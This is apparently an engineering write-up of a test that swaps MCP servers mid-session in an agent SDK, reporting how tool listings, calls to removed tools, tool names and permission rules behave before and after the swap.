| turn | tools in the model request | the fake model calls | outcome |
|---|---|---|---|
| T1, before | `mcp__alpha__ping` | `mcp__alpha__ping` | alpha's handler ran |
| `setMcpServers({ beta })` | | | `{ added: ['beta'], removed: ['alpha'], errors: {} }` |
| T2, after | `mcp__beta__pong` | `mcp__beta__pong` | beta's handler ran |
| T3, after | `mcp__beta__pong` | `mcp__alpha__ping` (removed) | `No such tool available: mcp__alpha__ping`, `is_error`; no handler ran |

- **The next request lists the new tools.** The T2 request (the first after the call) carried only beta's tool, and no request after the swap listed alpha's. The swap took effect with no restart and the session's turns kept working.
- **Removal is closed at call time.** A call to a removed server's tool returns a tool error to the model and never reaches the SDK handler, so the "refused before unlisted" ordering the IMM-2767 section asks for holds for in-process servers.
- **Tool names do not change.** They stay `mcp__<server>__<tool>`, so a name or a rule written for `mcp__alpha__ping` means the same thing before and after.
- **Permission rules are by name, and follow the set.** An allow rule `mcp__alpha__ping` (from `allowedTools`) never covered beta: beta's tool went to `canUseTool` (the only ask in the run), while alpha's did not. So a server added mid-session needs its allow rule added too (`mcp__<server>__*` or per tool), or it asks. No rule was needed for removal.
- **Status, observed in one run (not asserted by the test):** straight after the call, `mcpServerStatus()` showed beta as `pending` (alpha already gone), and the first request after the call (T2) still listed beta's tool. That suggests a turn started right after the call is fine, but one run is not proof: do not treat the call's return as "ready" for a status display, and re-probe if timing matters.
- **Not covered:** the replace semantics for servers that are not dynamic (settings, `.mcp.json`, plugins; see the `sdk.d.ts` note on `setMcpServers`), process-based servers (stdio, sse, http), and a call made while a turn is in flight (the probe calls it between turns, which matches the "a change reaches the run a few seconds late" threat model). The harness's dispatch server was not in the probe, so whether it counts as dynamic is still open; the IMM-2767 recommendation to send the full set, dispatch server included, stays the safe choice.
